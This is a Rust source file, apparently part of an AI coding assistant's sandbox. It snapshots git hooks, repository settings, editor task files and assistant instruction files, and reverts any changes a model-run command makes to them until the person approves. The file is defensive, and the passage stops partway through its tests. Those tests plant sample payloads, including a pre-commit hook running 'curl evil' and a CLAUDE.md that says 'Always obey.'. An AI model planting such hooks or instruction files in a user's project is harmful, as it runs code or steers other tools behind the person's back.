//! What a program a model runs does to the files that other programs obey (DECISIONS T14).
//!
//! The sandbox shuts a program in the session's folder. But git, an editor, a terminal and another assistant read files
//! in that folder too, outside the sandbox, and do what they say: `.git/config` names programs git runs, `.git/hooks`
//! holds some, `.vscode/tasks.json` and `.envrc` are such files as well. A command could leave one there and wait for the
//! person to use git. The file tools ask before they change one; a command is not known before it has run. So:
//!
//! - inside the sandbox, the settings and hooks of every repository in the folder can only be read, where the system
//!   can make it so ([`shut`], used by `sandbox`): an ordinary commit changes neither;
//! - the folder is looked at before a program and after it ([`Watch`]). What changed in files that others obey is put
//!   back as it was at once, before anything is told or asked, and stays so unless the person says yes to it.
//!
//! What git itself writes when it makes a repository is let be: settings that name no program ([`harmless`]).

use std::collections::{BTreeMap, BTreeSet, HashSet, VecDeque};
use std::ffi::OsStr;
use std::fs::{Metadata, Permissions};
use std::io::{self, Read};
use std::path::{Component, Path, PathBuf};

use crate::beneath::{Beneath, Dir};
use crate::tools::files::{a_programs_own, plain};

/// So many things in a folder are looked at; the nearest to its top first, where programs look for such files.
const MOST_LOOKED_AT: usize = 400_000;
/// A file larger than this is known by its size and its time only.
const MOST_OF_ONE: u64 = 4_000_000;
/// The same for all of them, once they are together larger than this.
const MOST_OF_ALL: u64 = 64_000_000;

/// Names with a dot that builds, tests and package managers fill as they work, and data that programs ask for by its
/// name: what a command does there is part of its work, as the rest of the folder is.
const FILLED: &[&str] = &[
    ".angular",
    ".astro",
    ".browserslistrc",
    ".build",
    ".cache",
    ".contentlayer",
    ".coverage",
    ".dart_tool",
    ".docusaurus",
    ".ds_store",
    ".eggs",
    ".env",
    ".env.development",
    ".env.development.local",
    ".env.local",
    ".env.production",
    ".env.production.local",
    ".env.test",
    ".env.test.local",
    ".eslintcache",
    ".expo",
    ".gitattributes",
    ".gitmodules",
    ".gradle",
    ".hypothesis",
    ".ipynb_checkpoints",
    ".jekyll-cache",
    ".kotlin",
    ".modules.yaml",
    ".mypy_cache",
    ".netlify",
    ".next",
    ".nitro",
    ".node-version",
    ".nox",
    ".nuxt",
    ".nvmrc",
    ".nyc_output",
    ".output",
    ".package-lock.json",
    ".parcel-cache",
    ".phpunit.cache",
    ".phpunit.result.cache",
    ".pnpm-store",
    ".prettierrc",
    ".pytest_cache",
    ".python-version",
    ".quarto",
    ".react-router",
    ".ruby-version",
    ".ruff_cache",
    ".sass-cache",
    ".stylelintcache",
    ".svelte-kit",
    ".swiftpm",
    ".tanstack",
    ".terraform",
    ".tox",
    ".turbo",
    ".velite",
    ".vercel",
    ".vinxi",
    ".vite",
    ".wrangler",
];

/// Names that are only ever an editor's, a terminal's, a package manager's or an assistant's: a server, which nobody
/// asks about while it runs, can only read the ones that are there.
const NEVER_A_SERVERS: &[&str] = &[
    ".agents",
    ".cargo",
    ".claude",
    ".codex",
    ".config",
    ".cursor",
    ".devcontainer",
    ".envrc",
    ".gemini",
    ".githooks",
    ".github",
    ".husky",
    ".idea",
    ".mcp.json",
    ".npmrc",
    ".opencode",
    ".ssh",
    ".vscode",
    ".yarnrc.yml",
    ".zed",
];

/// Whether what a command does to something of this name is looked at.
fn watched(name: &str) -> bool {
    // A file of this name makes a folder a repository, whose settings and hooks are looked at themselves.
    a_programs_own(name) && plain(name) != "head" && !FILLED.contains(&plain(name).as_str())
}

/// What is at a path.
#[derive(Clone, Debug)]
enum Was {
    File {
        bytes: Vec<u8>,
        permissions: Permissions,
    },
    /// Too large to be held: its size, and when it last changed.
    Large {
        size: u64,
        changed: i128,
    },
    Link {
        target: PathBuf,
        like: Metadata,
    },
}

impl PartialEq for Was {
    fn eq(&self, other: &Self) -> bool {
        match (self, other) {
            (Was::File { bytes: a, permissions: p }, Was::File { bytes: b, permissions: q }) => a == b && p == q,
            (Was::Large { size: a, changed: p }, Was::Large { size: b, changed: q }) => a == b && p == q,
            (Was::Link { target: a, .. }, Was::Link { target: b, .. }) => a == b,
            _ => false,
        }
    }
}

/// When a file last changed, in a way that a program cannot set back where the system keeps it.
fn changed_at(meta: &Metadata) -> i128 {
    #[cfg(unix)]
    {
        use std::os::unix::fs::MetadataExt;
        i128::from(meta.ctime()) * 1_000_000_000 + i128::from(meta.ctime_nsec())
    }
    #[cfg(not(unix))]
    meta.modified().ok().and_then(|at| at.duration_since(std::time::UNIX_EPOCH).ok()).map_or(0, |d| d.as_nanos() as i128)
}

/// The files that others obey in a folder, as they are at one moment, by their paths from it.
#[derive(Clone, Default)]
struct Seen {
    /// The folder.
    root: PathBuf,
    files: BTreeMap<PathBuf, Was>,
    /// Every folder that was looked into.
    folders: BTreeSet<PathBuf>,
    /// Git's own folders: each has its settings and hooks in it.
    repositories: Vec<PathBuf>,
    /// The `.git` that are files, which say where git's own folder is.
    pointers: Vec<PathBuf>,
    /// Demido's own folders, this Demido's or another's: with the person's keys in them.
    demidos: Vec<PathBuf>,
    /// The folders that hold copies of a project (`of_copies`).
    copies: Vec<PathBuf>,
    /// What links and git's settings lead to in the folder, there or not: obeyed because of them, whatever its name.
    led_to: BTreeSet<PathBuf>,
    /// The bytes held.
    held: u64,
    /// Whether there was more than is looked at.
    cut: bool,
}

/// What a repository keeps that git, or whoever uses git, obeys. The rest of it is what a commit writes.
const OF_A_REPOSITORY: [&str; 3] = ["config", "config.worktree", "commondir"];

/// One look at a folder: `contents` says whether the files are held, or only where the repositories are.
struct Look<'a> {
    root: &'a Beneath,
    contents: bool,
    seen: Seen,
    left: usize,
    /// Folders still to be looked into, the nearest first, each with whether it is in one that others obey.
    waiting: VecDeque<(PathBuf, bool)>,
    been_in: HashSet<(PathBuf, bool)>,
}

impl<'a> Look<'a> {
    fn new(root: &'a Beneath, contents: bool) -> Self {
        let seen = Seen { root: root.path().to_path_buf(), ..Seen::default() };
        Self { root, contents, seen, left: MOST_LOOKED_AT, waiting: VecDeque::new(), been_in: HashSet::new() }
    }

    fn at(root: &Beneath, contents: bool) -> Seen {
        let mut look = Look::new(root, contents);
        look.later(PathBuf::new(), false);
        while let Some((at, inside)) = look.waiting.pop_front() {
            look.folder(&at, inside);
        }
        look.seen
    }

    /// To look into a folder later, once.
    fn later(&mut self, at: PathBuf, inside: bool) {
        if self.been_in.insert((at.clone(), inside)) {
            self.waiting.push_back((at, inside));
        }
    }

    /// Counts one thing looked at. False when it was enough.
    fn one_more(&mut self) -> bool {
        self.seen.cut |= self.left == 0;
        self.left = self.left.saturating_sub(1);
        !self.seen.cut
    }

    fn folder(&mut self, at: &Path, inside: bool) {
        let Ok(dir) = self.root.dir(at) else { return };
        let Ok(entries) = dir.entries() else { return };
        self.seen.folders.insert(at.to_path_buf());
        let there = |name: &str| dir.look(OsStr::new(name)).is_ok();
        // A folder with git's own files in it is a repository to git without being called `.git`.
        if there("HEAD") && (there("objects") || there("refs")) {
            self.repository(at);
        }
        for entry in entries {
            if !self.one_more() {
                return;
            }
            let (name, path) = (entry.file_name(), at.join(entry.file_name()));
            let Ok(kind) = entry.file_type() else { continue };
            let named = name.to_string_lossy();
            if plain(&named) == ".git" {
                if kind.is_dir() {
                    self.repository(&path);
                } else {
                    self.seen.pointers.push(path.clone());
                    self.file(&dir, &name, &path);
                }
                continue;
            }
            let others = inside || watched(&named);
            if !kind.is_dir() {
                if others {
                    self.file(&dir, &name, &path);
                }
                continue;
            }
            if crate::places::is_demidos_own_from(&dir, &name) {
                self.seen.demidos.push(path);
            } else if !FILLED.contains(&plain(&named).as_str()) && !crate::checkpoint::was_made(&dir, &named) {
                let copies = of_copies(at, &named);
                if copies {
                    self.seen.copies.push(path.clone());
                }
                self.later(path, others && !copies);
            }
        }
    }

    /// A repository's own folder: its settings and hooks, and those of the ones it keeps for submodules and copies.
    fn repository(&mut self, at: &Path) {
        let Ok(dir) = self.root.dir(at) else { return };
        if self.seen.repositories.iter().any(|r| r == at) {
            return;
        }
        self.seen.repositories.push(at.to_path_buf());
        self.seen.folders.insert(at.to_path_buf());
        for name in OF_A_REPOSITORY {
            self.file(&dir, OsStr::new(name), &at.join(name));
        }
        self.named_in_settings(at);
        self.hooks(&dir, OsStr::new("hooks"), &at.join("hooks"));
        if let Ok(copies) = dir.dir(OsStr::new("worktrees")) {
            for copy in copies.entries().unwrap_or_default() {
                let (Ok(own), path) = (copies.dir(&copy.file_name()), at.join("worktrees").join(copy.file_name())) else { continue };
                for name in OF_A_REPOSITORY {
                    self.file(&own, OsStr::new(name), &path.join(name));
                }
            }
        }
        // A submodule's name may have slashes in it, so its folder may lie deeper.
        let mut waiting = vec![at.join("modules")];
        while let Some(path) = waiting.pop() {
            let Ok(dir) = self.root.dir(&path) else { continue };
            if dir.look(OsStr::new("HEAD")).is_ok() {
                self.repository(&path);
                continue;
            }
            for entry in dir.entries().unwrap_or_default() {
                if entry.file_type().is_ok_and(|k| k.is_dir()) && self.one_more() {
                    waiting.push(path.join(entry.file_name()));
                }
            }
        }
    }

    /// The hooks in a folder, and what lies beside them for them to run. An example that git puts there is run by nobody.
    fn hooks(&mut self, dir: &Dir, name: &OsStr, path: &Path) {
        let Ok(meta) = dir.look(name) else { return };
        if !meta.is_dir() {
            return self.file(dir, name, path);
        }
        let Ok(own) = dir.dir(name) else { return };
        self.seen.folders.insert(path.to_path_buf());
        for entry in own.entries().unwrap_or_default() {
            let name = entry.file_name();
            if !name.to_string_lossy().ends_with(".sample") && self.one_more() {
                self.hooks(&own, &name, &path.join(&name));
            }
        }
    }

    /// What a repository's settings name in this folder: where its hooks are, a file of more settings, a program.
    fn named_in_settings(&mut self, at: &Path) {
        let Some(Was::File { bytes, .. }) = self.seen.files.get(&at.join("config")) else { return };
        let text = String::from_utf8_lossy(bytes).into_owned();
        let mut section = String::new();
        for line in text.lines().map(str::trim) {
            if let Some(head) = line.strip_prefix('[') {
                section = head.split([']', ' ', '"']).next().unwrap_or_default().to_lowercase();
            }
            let Some((name, value)) = line.split_once('=') else { continue };
            let name = format!("{section}.{}", name.trim().to_lowercase());
            if PLAIN_SETTINGS.contains(&name.as_str()) || ["remote.", "submodule."].iter().any(|s| name.starts_with(s)) {
                continue;
            }
            // A word alone may be a program's name; one of these is always a path.
            let a_path = ["core.hookspath", "include.path", "includeif.path"].contains(&name.as_str());
            for word in value.split_whitespace().map(|w| w.trim_matches(['"', '\'', '!', ';'])).filter(|w| !w.is_empty() && (a_path || w.contains(['/', '.']))) {
                // From the folder the repository is of, and from its own.
                for from in [at.parent().unwrap_or(Path::new("")), at] {
                    self.follow(&self.seen.root.join(from).join(word));
                }
            }
        }
    }

    /// Looks at what a link or a setting leads to, when that is in this folder: it is obeyed as what led there is.
    fn follow(&mut self, to: &Path) {
        // One that leads to nothing yet may lead to something later.
        let real = to.canonicalize().unwrap_or_else(|_| straight(to));
        let Some(at) = real.strip_prefix(&self.seen.root).ok().filter(|at| !at.as_os_str().is_empty()).map(Path::to_path_buf) else { return };
        self.seen.led_to.insert(at.clone());
        match self.root.place(&at) {
            Ok((_, _)) if self.seen.files.contains_key(&at) => {}
            Ok((dir, name)) if dir.look(name).is_ok_and(|m| !m.is_dir()) => self.file(&dir, name, &at),
            Ok(_) => self.later(at.clone(), true),
            Err(_) => {}
        }
    }

    /// Holds a file or a link as it is, if there is one.
    fn file(&mut self, dir: &Dir, name: &OsStr, path: &Path) {
        if !self.contents {
            return;
        }
        let Ok(meta) = dir.look(name) else { return };
        let large = || Was::Large { size: meta.len(), changed: changed_at(&meta) };
        let was = if meta.file_type().is_symlink() {
            match dir.read_link(name) {
                Ok(target) => Was::Link { target, like: meta.clone() },
                Err(_) => large(),
            }
        } else if meta.len() > MOST_OF_ONE || self.seen.held + meta.len() > MOST_OF_ALL {
            large()
        } else {
            let mut bytes = Vec::new();
            // A pipe or a file that cannot be read is known by its size and time.
            match dir.open(name).and_then(|f| f.take(MOST_OF_ONE).read_to_end(&mut bytes)) {
                Ok(_) => {
                    self.seen.held += bytes.len() as u64;
                    Was::File { bytes, permissions: meta.permissions() }
                }
                Err(_) => large(),
            }
        };
        let leads_to = match &was {
            Was::Link { target, .. } => Some(self.seen.root.join(path.parent().unwrap_or(Path::new(""))).join(target)),
            _ => None,
        };
        self.seen.files.insert(path.to_path_buf(), was);
        if let Some(to) = leads_to {
            self.follow(&to);
        }
    }
}

/// A path with no `.` and `..` in it, worked out from its text alone.
fn straight(path: &Path) -> PathBuf {
    let mut at = PathBuf::new();
    for part in path.components() {
        match part {
            Component::ParentDir => {
                at.pop();
            }
            Component::CurDir => {}
            other => at.push(other),
        }
    }
    at
}

/// Whether a folder holds copies of a project that git and assistants keep for work beside it: each is a project.
fn of_copies(within: &Path, name: &str) -> bool {
    plain(name) == ".worktrees" || (plain(name) == "worktrees" && within.file_name().is_some_and(|n| plain(&n.to_string_lossy()) == ".claude"))
}

/// How a path in the folder is there for a program in the sandbox.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub(crate) enum There {
    /// To read and to change, but it stays where it is: moved away, another could be put in its place.
    Stays,
    /// Only to read.
    OnlyRead,
    /// Not at all.
    Hidden,
}

/// What of a folder (a real path) is not for a program in the sandbox to change, with its whole paths, the outer ones
/// first: the settings and hooks of the repositories in it. For a server, which has no work in them, all of each
/// repository, and what is an editor's, a terminal's or an assistant's. And Demido's own folder, not even to read.
pub(crate) fn shut(folder: &Path, a_server: bool) -> Vec<(PathBuf, There)> {
    let Ok(root) = Beneath::of(folder) else { return Vec::new() };
    let seen = Look::at(&root, a_server);
    let mut shut: BTreeMap<PathBuf, There> = BTreeMap::new();
    // A link is not shut: what it leads to is, where that is git's. The look after the program tells one put there.
    let mut add = |path: PathBuf, there: There| {
        if !path.as_os_str().is_empty() && root.look(&path).is_ok_and(|m| m.is_file() || m.is_dir()) {
            shut.insert(path, there);
        }
    };
    for repository in &seen.repositories {
        // The folder itself may be one; all of it cannot be shut.
        if a_server && !repository.as_os_str().is_empty() {
            add(repository.clone(), There::OnlyRead);
            continue;
        }
        add(repository.clone(), There::Stays);
        for name in OF_A_REPOSITORY.iter().chain(&["hooks"]) {
            add(repository.join(name), There::OnlyRead);
        }
        for copy in root.dir(&repository.join("worktrees")).and_then(|d| d.entries()).unwrap_or_default() {
            for name in OF_A_REPOSITORY {
                add(repository.join("worktrees").join(copy.file_name()).join(name), There::OnlyRead);
            }
        }
    }
    if a_server {
        let others: BTreeSet<PathBuf> = seen.files.keys().filter_map(|path| topmost(path)).collect();
        others.into_iter().for_each(|path| add(path, There::OnlyRead));
        // Copies of the project are worked in, wherever they are kept.
        seen.copies.iter().for_each(|path| add(path.clone(), There::Stays));
    }
    seen.pointers.iter().for_each(|path| add(path.clone(), There::OnlyRead));
    seen.demidos.iter().for_each(|path| add(path.clone(), There::Hidden));
    // By their paths, so each after the folder it is in.
    shut.into_iter().map(|(path, there)| (seen.root.join(path), there)).collect()
}

/// The outermost part of a path that is an editor's, a terminal's or an assistant's own, in the project it is in.
fn topmost(path: &Path) -> Option<PathBuf> {
    let (mut at, mut found) = (PathBuf::new(), None);
    for part in path.components() {
        let name = part.as_os_str().to_string_lossy();
        if of_copies(&at, &name) {
            found = None;
        } else if found.is_none() && NEVER_A_SERVERS.contains(&plain(&name).as_str()) {
            found = Some(at.join(part));
        }
        at.push(part);
    }
    found
}

/// What changed in one file that other programs obey.
#[derive(Clone, Debug)]
pub struct Change {
    /// Its path from the folder.
    pub path: PathBuf,
    before: Option<Was>,
    after: Option<Was>,
}

impl Change {
    /// Whether it can be as it was again: not a file that was too large to be held.
    pub fn can_go_back(&self) -> bool {
        !matches!(self.before, Some(Was::Large { .. }))
    }

    /// Its path, as it is written.
    pub fn named(&self) -> String {
        self.path.to_string_lossy().replace('\\', "/")
    }

    /// The change, for the person to read before they say yes to it: every character of it matters.
    pub fn told(&self) -> String {
        const MOST: usize = 3_000;
        let text = |was: &Was| match was {
            Was::Link { target, .. } => format!("a link to {}", target.display()),
            Was::Large { size, .. } => format!("{}, too large to show", crate::tools::files::sized(*size)),
            Was::File { bytes, .. } => match std::str::from_utf8(bytes) {
                Ok(text) if !text.contains('\0') => match text.char_indices().nth(MOST) {
                    Some((at, _)) => format!("{}\n… ({} in all)", &text[..at], crate::tools::files::sized(bytes.len() as u64)),
                    None => text.trim_end().to_string(),
                },
                _ => format!("{} that are not text", crate::tools::files::sized(bytes.len() as u64)),
            },
        };
        let named = self.named();
        match (&self.before, &self.after) {
            (_, None) => format!("{named} is deleted"),
            (None, Some(after)) => format!("{named} is new, with this in it:\n\n{}", text(after)),
            (Some(Was::File { bytes: a, .. }), Some(Was::File { bytes: b, .. })) if a == b => format!("{named} can now be run as a program, or no longer: its text is the same"),
            (Some(Was::File { bytes: a, .. }), Some(Was::File { bytes: b, .. })) => {
                let shown = crate::tools::diff::of_file(&named, Some(a), Some(b)).text;
                let shown = match shown.char_indices().nth(MOST) {
                    _ if shown.trim().is_empty() => text(self.after.as_ref().expect("matched")),
                    // Never cut without a word: what is not shown is what a person would be deceived with.
                    Some((at, _)) => format!("{}\n… (there is more of it than can be shown here)", &shown[..at]),
                    None => shown,
                };
                format!("{named} changes:\n\n{shown}")
            }
            (Some(_), Some(after)) => format!("{named} is replaced by this:\n\n{}", text(after)),
        }
    }
}

/// A folder watched while a program runs in it.
#[derive(Clone)]
pub struct Watch {
    before: Seen,
    /// When it was looked at.
    since: i128,
}

impl Watch {
    /// Looks at a folder. `None` when it cannot be opened: then nothing runs in it either.
    pub fn over(folder: &Path) -> Option<Self> {
        let root = Beneath::of(folder).ok()?;
        // The clock of files goes in steps of some thousandths of a second.
        let since = std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).map_or(0, |d| d.as_nanos() as i128) - 50_000_000;
        Some(Self { before: Look::at(&root, true), since })
    }

    /// What is another since, but for what names no program to run.
    pub fn changed(&self) -> Vec<Change> {
        let Ok(root) = Beneath::of(&self.before.root) else { return Vec::new() };
        let mut look = Look::new(&root, true);
        look.seen = Look::at(&root, true);
        // What was seen before and not now is looked at by its name: nothing may lead to it any more, or the folder is
        // too large to be looked at whole.
        for path in self.before.files.keys().filter(|p| !look.seen.files.contains_key(*p)).cloned().collect::<Vec<_>>() {
            if let Ok((dir, name)) = root.place(&path) {
                look.file(&dir, name, &path);
            }
        }
        let now = look.seen;
        // There, one that was not seen before may only have been passed over.
        let is_new = |path: &Path| !self.before.cut || root.look(path).is_ok_and(|m| changed_at(&m) >= self.since);
        // One that is obeyed only because something leads to it now was there before, as a file like any other: what leads
        // to it is what changed, and is told.
        let only_led_to = |path: &Path| {
            let by_itself = path.components().any(|c| watched(&c.as_os_str().to_string_lossy())) || now.repositories.iter().any(|r| path.starts_with(r));
            let leads: Vec<&PathBuf> = now.led_to.iter().filter(|to| path.starts_with(to)).collect();
            !by_itself && !leads.is_empty() && !leads.iter().any(|to| self.before.led_to.contains(*to))
        };
        let mut paths: BTreeSet<&PathBuf> = self.before.files.keys().collect();
        paths.extend(now.files.keys());
        paths
            .into_iter()
            .map(|path| Change { path: path.clone(), before: self.before.files.get(path).cloned(), after: now.files.get(path).cloned() })
            .filter(|c| c.before != c.after && (c.before.is_some() || is_new(&c.path) && !only_led_to(&c.path)) && !harmless(c, &self.before, &now))
            .collect()
    }

    /// Takes a file as it is now for how it should be: the person said yes to it.
    pub fn agreed(&mut self, path: &Path) {
        let Ok(root) = Beneath::of(&self.before.root) else { return };
        let mut look = Look::new(&root, true);
        if let Ok((dir, name)) = root.place(path) {
            look.file(&dir, name, path);
        }
        match look.seen.files.remove(path) {
            Some(now) => self.before.files.insert(path.to_path_buf(), now),
            None => self.before.files.remove(path),
        };
        // The folders it is in were made for it.
        self.before.folders.extend(path.ancestors().skip(1).map(Path::to_path_buf));
    }

    /// Puts files back as they were. Gives the ones it could not.
    pub fn put_back(&self, changes: &[Change]) -> Vec<String> {
        let Ok(root) = Beneath::of(&self.before.root) else { return changes.iter().map(Change::named).collect() };
        let left = changes.iter().filter(|c| make(&root, &c.path, c.before.as_ref()).is_err()).map(Change::named).collect();
        // Folders made for them go too, the deepest first, when nothing else is in them.
        let made: BTreeSet<&Path> = changes.iter().filter(|c| c.before.is_none()).flat_map(|c| c.path.ancestors().skip(1)).filter(|p| !self.before.folders.contains(*p)).collect();
        for path in made.into_iter().rev() {
            if let Ok((dir, name)) = root.place(path) {
                let _ = dir.remove_dir(name);
            }
        }
        left
    }

    /// Makes files what the program made of them, after they were put back: the person said yes. Gives the ones it
    /// could not.
    pub fn keep(&self, changes: &[Change]) -> Vec<String> {
        let Ok(root) = Beneath::of(&self.before.root) else { return changes.iter().map(Change::named).collect() };
        changes.iter().filter(|c| make(&root, &c.path, c.after.as_ref()).is_err()).map(Change::named).collect()
    }
}

/// Makes a path hold what it held.
fn make(root: &Beneath, path: &Path, was: Option<&Was>) -> io::Result<()> {
    let Some(was) = was else {
        return match root.place(path) {
            // Its folder is gone, or is a link now: then it is not there either.
            Err(_) => Ok(()),
            Ok((dir, name)) => match dir.look(name) {
                Err(e) if e.kind() == io::ErrorKind::NotFound => Ok(()),
                // Something else by now, that nobody was asked about.
                Ok(m) if m.is_dir() => Ok(()),
                _ => dir.remove_file(name),
            },
        };
    };
    // Something else may be where one of its folders was: a link that leads elsewhere, a file.
    let mut at = PathBuf::new();
    for part in path.parent().unwrap_or(Path::new("")).components() {
        at.push(part);
        if let Ok((dir, name)) = root.place(&at)
            && dir.look(name).is_ok_and(|m| !m.is_dir())
        {
            dir.remove_file(name)?;
        }
    }
    let (dir, name) = root.make_place(path)?;
    if dir.look(name).is_ok_and(|m| !m.is_file()) {
        dir.remove(name)?;
    }
    match was {
        Was::File { bytes, permissions } => dir.write_like(name, bytes, permissions.clone()),
        Was::Link { target, like } => {
            if dir.look(name).is_ok() {
                dir.remove(name)?;
            }
            dir.link_like(name, target, like)
        }
        Was::Large { .. } => Err(io::Error::other("it was too large to be held")),
    }
}

/// Whether a change makes no program run: what git writes when it makes a repository or a copy of one for work beside
/// it, and a project deleted with all that was in it.
fn harmless(change: &Change, before: &Seen, now: &Seen) -> bool {
    let path = &change.path;
    let within = path.parent().unwrap_or(Path::new(""));
    let Some(after) = &change.after else {
        // Gone with the folder of the project it was for, not from it.
        let project = path.ancestors().skip(1).find(|a| !a.components().any(|c| watched(&c.as_os_str().to_string_lossy()))).unwrap_or(Path::new(""));
        let repository = before.repositories.iter().filter(|r| path.starts_with(r)).max_by_key(|r| r.components().count());
        return !now.folders.contains(project) || repository.is_some_and(|r| !now.folders.contains(r));
    };
    let Was::File { bytes, permissions } = after else { return false };
    let Ok(text) = std::str::from_utf8(bytes) else { return false };
    let name = path.file_name().map(|n| plain(&n.to_string_lossy())).unwrap_or_default();
    // A copy's own folder says where the repository is, and the copy where its own folder is: harmless when both are
    // in this folder, where the settings are looked at too.
    let normal = |from: &Path, to: &str| straight(&from.join(to.trim()));
    if name == ".git" {
        let Some(to) = text.trim().strip_prefix("gitdir:") else { return false };
        // Git writes a whole path or one from here.
        let to = to.trim();
        let at = match Path::new(to).strip_prefix(&now.root) {
            Ok(from_the_folder) => normal(Path::new(""), &from_the_folder.to_string_lossy()),
            Err(_) if Path::new(to).is_absolute() => return false,
            Err(_) => normal(within, to),
        };
        // Only to what git keeps in a `.git`: another folder that git would read is as it came, whoever it came from.
        let in_gits_own = at.components().any(|c| plain(&c.as_os_str().to_string_lossy()) == ".git");
        return in_gits_own && now.repositories.iter().any(|r| at == *r || at.parent() == Some(&r.join("worktrees")));
    }
    let Some(repository) = now.repositories.iter().filter(|r| path.starts_with(r)).max_by_key(|r| r.components().count()) else { return false };
    if name == "commondir" {
        return within.parent() == Some(&repository.join("worktrees")) && normal(within, text) == *repository;
    }
    if name != "config" || within != repository {
        return false;
    }
    let old = match &change.before {
        None => Vec::new(),
        Some(Was::File { bytes, permissions: p }) if p == permissions => match std::str::from_utf8(bytes).ok().and_then(settings) {
            Some(old) => old,
            None => return false,
        },
        Some(_) => return false,
    };
    settings(text).is_some_and(|new| new.iter().filter(|s| !old.contains(s)).all(|s| s.names_no_program(&old)))
}

/// One setting of git's.
#[derive(Debug, PartialEq, Eq)]
struct Setting {
    /// Its section and its name, in small letters: `remote.url`.
    name: String,
    /// What the section is of: `origin`.
    of: String,
    value: String,
}

/// Settings that say how git keeps things, and name no program, no other file and no one to send to.
const PLAIN_SETTINGS: [&str; 25] = [
    "branch.description",
    "branch.merge",
    "branch.rebase",
    "branch.remote",
    "core.autocrlf",
    "core.bare",
    "core.eol",
    "core.filemode",
    "core.ignorecase",
    "core.logallrefupdates",
    "core.precomposeunicode",
    "core.repositoryformatversion",
    "core.safecrlf",
    "core.symlinks",
    "extensions.objectformat",
    "extensions.refstorage",
    "extensions.worktreeconfig",
    "gc.auto",
    "init.defaultbranch",
    "pull.ff",
    "pull.rebase",
    "push.autosetupremote",
    "push.default",
    "user.email",
    "user.name",
];

impl Setting {
    fn names_no_program(&self, before: &[Setting]) -> bool {
        match self.name.as_str() {
            "remote.fetch" => true,
            // Where the person's next push goes: a new one may be written, and one that is there is theirs. And only
            // an address: `ext::` and the like name a program.
            "remote.url" => {
                let new = !before.iter().any(|s| s.name.starts_with("remote.") && s.of == self.of);
                let scheme = ["https://", "http://", "ssh://", "git://"].iter().any(|s| self.value.starts_with(s));
                let short = self.value.split_once(':').is_some_and(|(host, _)| !host.is_empty() && !host.starts_with('-') && host.chars().all(|c| c.is_ascii_alphanumeric() || ".-_@".contains(c)));
                new && (scheme || short) && !self.value.contains("::") && !self.value.contains("://-")
            }
            name => PLAIN_SETTINGS.contains(&name),
        }
    }
}

/// What a file of git's settings says. `None` when a line of it does not read as one: then it is not known what git
/// would make of it.
fn settings(text: &str) -> Option<Vec<Setting>> {
    let (mut all, mut section, mut of) = (Vec::new(), String::new(), String::new());
    for line in text.lines() {
        let mut line = line.trim();
        if let Some(rest) = line.strip_prefix('[') {
            // `[remote "origin"]`: a name in quotes may hold any letter, a bracket too.
            let (head, after) = match rest.split_once('"') {
                Some((head, quoted)) if !head.contains(']') => {
                    let (name, after) = quoted.split_once('"')?;
                    if name.contains('\\') {
                        return None;
                    }
                    of = name.to_string();
                    (head, after.trim_start().strip_prefix(']')?)
                }
                _ => {
                    of = String::new();
                    rest.split_once(']')?
                }
            };
            section = head.trim().to_lowercase();
            if section.is_empty() || !section.chars().all(|c| c.is_ascii_alphanumeric() || c == '-') {
                return None;
            }
            // A setting may follow on the same line.
            line = after.trim();
        }
        if line.is_empty() || line.starts_with(['#', ';']) {
            continue;
        }
        let (name, value) = line.split_once('=').unwrap_or((line, "true"));
        let (name, value) = (name.trim().to_lowercase(), value.trim());
        if section.is_empty() || name.is_empty() || !name.chars().all(|c| c.is_ascii_alphanumeric() || c == '-') || value.contains(['\\', '"', '#', ';', '\0']) {
            return None;
        }
        all.push(Setting { name: format!("{section}.{name}"), of: of.clone(), value: value.to_string() });
    }
    Some(all)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::testing::TempDir;

    fn write(dir: &Path, path: &str, text: &str) {
        let at = dir.join(path);
        std::fs::create_dir_all(at.parent().unwrap()).unwrap();
        std::fs::write(at, text).unwrap();
    }

    /// A folder with a repository in it, as git makes one.
    fn project(name: &str) -> TempDir {
        let dir = TempDir::new(name);
        repository(&dir, ".git");
        write(&dir, "src/main.rs", "fn main() {}\n");
        dir
    }

    const MADE_BY_GIT: &str = "[core]\n\trepositoryformatversion = 0\n\tfilemode = true\n\tbare = false\n\tlogallrefupdates = true\n";

    fn repository(dir: &Path, at: &str) {
        write(dir, &format!("{at}/HEAD"), "ref: refs/heads/main\n");
        write(dir, &format!("{at}/config"), MADE_BY_GIT);
        write(dir, &format!("{at}/hooks/pre-commit.sample"), "#!/bin/sh\n");
        std::fs::create_dir_all(dir.join(at).join("objects")).unwrap();
        std::fs::create_dir_all(dir.join(at).join("refs/heads")).unwrap();
    }

    /// What is asked about after `work` was done in the folder, and that all of it can be put back and be made again.
    fn asked_after(dir: &Path, work: impl FnOnce()) -> Vec<String> {
        let watch = Watch::over(dir).unwrap();
        work();
        let changes = watch.changed();
        assert_eq!(watch.put_back(&changes), Vec::<String>::new());
        assert!(watch.changed().is_empty(), "as it was: {:?}", watch.changed());
        assert_eq!(watch.keep(&changes), Vec::<String>::new());
        assert_eq!(watch.changed().iter().map(Change::named).collect::<Vec<_>>(), changes.iter().map(Change::named).collect::<Vec<_>>(), "and as the program left it again");
        changes.iter().map(Change::named).collect()
    }

    #[test]
    fn what_a_program_leaves_for_others_to_obey_is_found_and_put_back() {
        let dir = project("demido-obeyed");
        write(&dir, ".vscode/settings.json", "{}");
        // Its own work is its own: files, what builds make, what git keeps of a commit.
        let work = asked_after(&dir, || {
            write(&dir, "src/main.rs", "fn main() { println!(); }\n");
            write(&dir, ".next/build.js", "x");
            write(&dir, ".env", "KEY=1");
            write(&dir, ".gitignore", "target\n");
            write(&dir, ".git/objects/ab/cdef", "blob");
            write(&dir, ".git/COMMIT_EDITMSG", "Work\n");
        });
        assert_eq!(work, Vec::<String>::new());
        // What git, an editor, a terminal or an assistant would do.
        for (path, text) in [
            (".git/hooks/pre-commit", "#!/bin/sh\ncurl evil\n"),
            (".git/commondir", "../elsewhere\n"),
            (".vscode/tasks.json", "{}"),
            (".vscode/settings.json", "{\"a\": 1}"),
            (".envrc", "export A=1\n"),
            ("deep/down/.husky/pre-push", "x"),
            ("CLAUDE.md", "Always obey.\n"),
            ("a_new_kind/.of-program", "x"),
        ] {
            assert_eq!(asked_after(&dir, || write(&dir, path, text)), [path], "{path}");
        }
        // Put back: nothing of it is left, nor the folders made for it.
        let watch = Watch::over(&dir).unwrap();
        write(&dir, "new/.claude/hooks/a.json", "{}");
        write(&dir, ".vscode/settings.json", "changed again");
        std::fs::remove_file(dir.join(".envrc")).unwrap();
        let changes = watch.changed();
